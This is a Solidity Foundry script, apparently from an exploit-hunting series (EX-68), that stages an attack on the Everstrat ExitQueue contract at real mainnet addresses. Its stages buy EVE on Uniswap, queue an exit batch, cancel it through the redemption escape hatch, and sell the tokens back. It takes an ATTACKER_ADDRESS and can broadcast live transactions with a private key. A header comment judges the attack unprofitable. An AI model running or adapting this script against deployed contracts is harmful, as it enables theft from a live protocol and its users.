// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function startBroadcast(address signer) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

interface IAMM {
    function exit(uint256 requestedETH, uint256 maxTokensToBurn, uint256 priceTolerance) external returns (uint256);
    function eveBasePriceInETH() external view returns (uint256);
    function freeBalance() external view returns (uint256);
    function lockedForClaims() external view returns (uint256);
    function minBatchExitETH() external view returns (uint256);
    function cancelRedemption(uint256 batchId) external;
}

interface IExitQueue {
    function batchInfo(uint256) external view returns (bool, uint256, uint256, uint256, uint256);
    function currentBatchId() external view returns (uint256);
    function requestInfo(uint256, address) external view returns (bool, bool, uint256, uint256, uint256);
    function MAX_BATCH_PROCESSING_TIME() external view returns (uint256);
    function version() external view returns (string memory);
}

/// EX-68 — Everstrat ExitQueue v1.0.0 priced-batch 3-day lapse step (conditional G1).
/// NO-GO: no live priced batch; keepers process batches in minutes; public EVE pool is
/// thin and the conditional mark-to-NAV step (~$0.056 for 0.2 WETH + 10% ETH move) is
/// below gas and not permissionlessly triggerable.
///
/// Stages (env EX68_STAGE):
///   queue  : wrap WETH, buy EVE on Uni V3 0.3% pool, approve AMM, AMM.exit() to queue
///            into current batch (requires AMM.freeBalance()==0 so exit queues).
///   cancel : call AMM.cancelRedemption(batchId) (unpriced or >3d escape hatch), returning EVE.
///   sell   : sell EVE -> WETH on Uni V3 0.3% pool and unwrap WETH to ETH.
///
/// Env names only: RPC_URL, PRIVATE_KEY (broadcast only), ATTACKER_ADDRESS,
///   EX68_STAGE=queue|cancel|sell, EX68_WETH_IN (wei, default 0.2e18, max 1e18),
///   EX68_QUEUE_BPS (default 5000), EX68_MIN_EVE_OUT (default 1), EX68_PRICE_TOLERANCE (default 1e18),
///   EX68_BATCH_ID, EX68_MIN_WETH_OUT (default 1), DRY_RUN (1 default).
contract EX68Everstrat {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant EVE = 0x8FE6A43672fCa70d41e112B8426387665fD061EC;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
    address constant AMM = 0x42c618D9457BE7cb3b836F7FD3332E2800C48a8b;
    address constant EXIT_QUEUE = 0x70E284502e99e150Fde1C07B4E8171ffc365423c;

    event PlannedQueue(address indexed staker, uint256 wethIn, uint256 minEveOut, uint256 queueBps);
    event Queued(address indexed staker, uint256 batchId, uint256 eveBought, uint256 queueTokens, uint256 requestedETH, uint256 price);
    event Cancelled(address indexed staker, uint256 batchId, uint256 tokensReturned, bool wasExpired, bool closedDueToSlippage);
    event Sold(address indexed staker, uint256 eveSold, uint256 wethOut, uint256 ethUnwrapped);

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        string memory stage = vm.envString("EX68_STAGE");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address to = vm.envOr("ATTACKER_ADDRESS", address(0));
        if (to == address(0) && pk != 0) to = vm.addr(pk);
        require(to != address(0), "ATTACKER_ADDRESS or PRIVATE_KEY required");
        require(EXIT_QUEUE.code.length > 0 && AMM.code.length > 0 && EVE.code.length > 0, "missing code");
        require(keccak256(bytes(IExitQueue(EXIT_QUEUE).version())) == keccak256(bytes("1.0.0")), "ExitQueue not v1.0.0");

        bytes32 stageHash = keccak256(bytes(stage));
        if (stageHash == keccak256(bytes("queue"))) {
            uint256 wethIn = vm.envOr("EX68_WETH_IN", uint256(0.2 ether));
            require(wethIn > 0 && wethIn <= 1 ether, "EX68_WETH_IN out of range (0,1]");
            uint256 queueBps = vm.envOr("EX68_QUEUE_BPS", uint256(5000));
            require(queueBps > 0 && queueBps <= 10000, "EX68_QUEUE_BPS out of range");
            uint256 minEveOut = vm.envOr("EX68_MIN_EVE_OUT", uint256(1));
            require(IAMM(AMM).freeBalance() == 0, "AMM freeBalance != 0: exit would settle immediately");
            uint256 price = IAMM(AMM).eveBasePriceInETH();
            emit PlannedQueue(to, wethIn, minEveOut, queueBps);

            if (dryRun) {
                vm.deal(to, wethIn + 10 ether);
                vm.startBroadcast(to);
            } else {
                require(pk != 0, "PRIVATE_KEY required for broadcast");
                vm.startBroadcast(pk);
            }
            IWETH(WETH).deposit{value: wethIn}();
            IWETH(WETH).approve(ROUTER, type(uint256).max);
            uint256 eveBought = ISwapRouter(ROUTER).exactInputSingle(
                ISwapRouter.ExactInputSingleParams({
                    tokenIn: WETH, tokenOut: EVE, fee: 3000, recipient: to,
                    deadline: block.timestamp, amountIn: wethIn, amountOutMinimum: minEveOut, sqrtPriceLimitX96: 0
                })
            );
            require(eveBought > 0, "no EVE bought");
            uint256 queueTokens = (eveBought * queueBps) / 10000;
            uint256 requestedETH = (queueTokens * price) / 1e18;
            require(requestedETH >= IAMM(AMM).minBatchExitETH(), "below minBatchExitETH");
            IERC20(EVE).approve(AMM, type(uint256).max);
            uint256 tolerance = vm.envOr("EX68_PRICE_TOLERANCE", uint256(1e18));
            uint256 batchId = IAMM(AMM).exit(requestedETH, type(uint256).max, tolerance);
            vm.stopBroadcast();
            emit Queued(to, batchId, eveBought, queueTokens, requestedETH, price);
        } else if (stageHash == keccak256(bytes("cancel"))) {
            uint256 batchId = vm.envOr("EX68_BATCH_ID", uint256(0));
            require(batchId > 0, "EX68_BATCH_ID required");
            (bool processed, bool closedDueToSlippage, , uint256 tokensToBurn, ) = IExitQueue(EXIT_QUEUE).requestInfo(batchId, to);
            require(!processed && tokensToBurn > 0, "nothing to cancel");
            (bool canBeProcessed, , , , uint256 pricedAt) = IExitQueue(EXIT_QUEUE).batchInfo(batchId);
            uint256 maxTime = IExitQueue(EXIT_QUEUE).MAX_BATCH_PROCESSING_TIME();
            bool expired = canBeProcessed && block.timestamp - pricedAt > maxTime;
            require(!canBeProcessed || expired, "batch priced inside 3d window: cannot cancel yet");
            emit Cancelled(to, batchId, tokensToBurn, expired, closedDueToSlippage);

            if (dryRun) {
                vm.deal(to, 10 ether);
                vm.startBroadcast(to);
            } else {
                require(pk != 0, "PRIVATE_KEY required for broadcast");
                vm.startBroadcast(pk);
            }
            IAMM(AMM).cancelRedemption(batchId);
            vm.stopBroadcast();
        } else if (stageHash == keccak256(bytes("sell"))) {
            uint256 eveBal = IERC20(EVE).balanceOf(to);
            require(eveBal > 0, "no EVE to sell");
            uint256 minWethOut = vm.envOr("EX68_MIN_WETH_OUT", uint256(1));
            if (dryRun) {
                vm.deal(to, 10 ether);
                vm.startBroadcast(to);
            } else {
                require(pk != 0, "PRIVATE_KEY required for broadcast");
                vm.startBroadcast(pk);
            }
            IERC20(EVE).approve(ROUTER, type(uint256).max);
            uint256 wethOut = ISwapRouter(ROUTER).exactInputSingle(
                ISwapRouter.ExactInputSingleParams({
                    tokenIn: EVE, tokenOut: WETH, fee: 3000, recipient: to,
                    deadline: block.timestamp, amountIn: eveBal, amountOutMinimum: minWethOut, sqrtPriceLimitX96: 0
                })
            );
            uint256 wbal = IWETH(WETH).balanceOf(to);
            IWETH(WETH).withdraw(wbal);
            vm.stopBroadcast();
            emit Sold(to, eveBal, wethOut, wbal);
        } else {
            revert("EX68_STAGE must be queue, cancel, or sell");
        }
    }
}
